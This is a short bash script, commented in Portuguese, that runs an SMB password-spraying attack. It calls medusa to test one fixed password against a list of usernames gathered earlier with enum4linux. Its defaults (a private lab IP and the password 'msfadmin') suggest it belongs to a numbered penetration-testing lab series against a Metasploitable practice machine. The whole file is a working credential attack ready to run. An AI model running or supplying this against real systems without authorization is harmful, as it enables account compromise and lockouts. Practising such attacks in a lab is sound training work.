#!/bin/bash
# Password spraying em SMB: uma senha fixa testada contra varios usuarios
# (usuarios obtidos via enumeracao com enum4linux no script 01_recon.sh).
# Uso: ./04_smb_spray.sh <ip_do_alvo> <senha>

ALVO="${1:-192.168.56.102}"
SENHA="${2:-msfadmin}"
DIR="$(dirname "$0")/.."

medusa -h "$ALVO" \
  -U "$DIR/wordlists/usuarios_smb.txt" \
  -p "$SENHA" \
  -M smbnt \
  -t 1
